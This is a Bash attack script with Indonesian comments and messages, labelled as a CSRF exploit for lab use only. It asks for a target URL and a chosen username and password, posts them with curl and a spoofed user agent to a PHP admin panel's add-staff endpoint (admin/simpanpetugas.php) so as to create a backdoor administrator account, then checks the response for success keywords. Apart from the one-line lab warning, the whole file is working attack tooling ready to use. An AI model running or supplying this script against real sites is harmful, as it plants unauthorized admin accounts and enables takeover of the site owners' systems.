#!/bin/bash

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

clear
echo -e "${CYAN}====================================================${NC}"
echo -e "${CYAN}   🚀 CSRF EXPLOIT - AUTO INJECT ADMIN (LAB ONLY)   ${NC}"
echo -e "${CYAN}====================================================${NC}"
echo -e "${YELLOW}⚠️  HANYA UNTUK LAB LOKAL! JANGAN KE WEBSITE ASLI!${NC}"
echo ""

# 1. Input Data
read -p "URL Target (contoh: http://lab.sch.id): " BASE_URL
read -p "Nama Petugas (contoh: HackerLab): " NAMA
read -p "Username Baru (contoh: backdoor): " USERNAME
read -p "Password Baru (contoh: P@ssw0rd123): " PASSWORD

# Hilangkan trailing slash
BASE_URL=$(echo "$BASE_URL" | sed 's:/*$::')

# 2. URL Endpoint (sesuai form HTML kamu)
ENDPOINT="$BASE_URL/admin/simpanpetugas.php"

echo ""
echo -e "${YELLOW}[*] Target Endpoint: $ENDPOINT${NC}"
echo -e "${YELLOW}[*] Mengirim data via POST...${NC}"
echo ""

# 3. Eksekusi Curl (Meniru aksi form HTML)
# Menggunakan -L (follow redirect), -d (data POST), -c (simpan cookie)
RESPONSE=$(curl -s -L -w "\n%{http_code}" \
  -c /tmp/csrf_cookies.txt \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
  -d "nama=$NAMA" \
  -d "username=$USERNAME" \
  -d "pass=$PASSWORD" \
  "$ENDPOINT")

# Pisahkan body dan status code
HTTP_STATUS=$(echo "$RESPONSE" | tail -n1)
BODY=$(echo "$RESPONSE" | sed '$d')

echo -e "${CYAN}====================================================${NC}"
echo -e "${CYAN}   📡 HASIL RESPON SERVER                          ${NC}"
echo -e "${CYAN}====================================================${NC}"
echo -e "HTTP Status: ${GREEN}$HTTP_STATUS${NC}"
echo ""
echo -e "${YELLOW}Body Response (Cuplikan):${NC}"
echo "$BODY" | head -n 20 | sed 's/</ </g' # Tampilkan 20 baris pertama

# 4. Deteksi Keberhasilan (Berdasarkan Response)
if echo "$BODY" | grep -qiE "berhasil|sukses|success|ditambahkan|tersimpan|petugas baru"; then
    echo ""
    echo -e "${GREEN}✅ [VULNERABLE] Kemungkinan akun berhasil ditambahkan!${NC}"
    echo -e "${GREEN}   Coba login ke $BASE_URL/admin/login.php dengan:${NC}"
    echo -e "   👤 Username: $USERNAME"
    echo -e "   🔑 Password: $PASSWORD"
else
    echo ""
    echo -e "${RED}❌ [GAGAL] Tidak ada indikasi keberhasilan.${NC}"
    echo -e "${YELLOW}   Kemungkinan penyebab:${NC}"
    echo -e "   1. Endpoint tidak ada (404)"
    echo -e "   2. Ada validasi CSRF Token (Aman)"
    echo -e "   3. Butuh sesi login admin (Cookie) yang valid"
fi

echo ""
echo -e "${CYAN}====================================================${NC}"
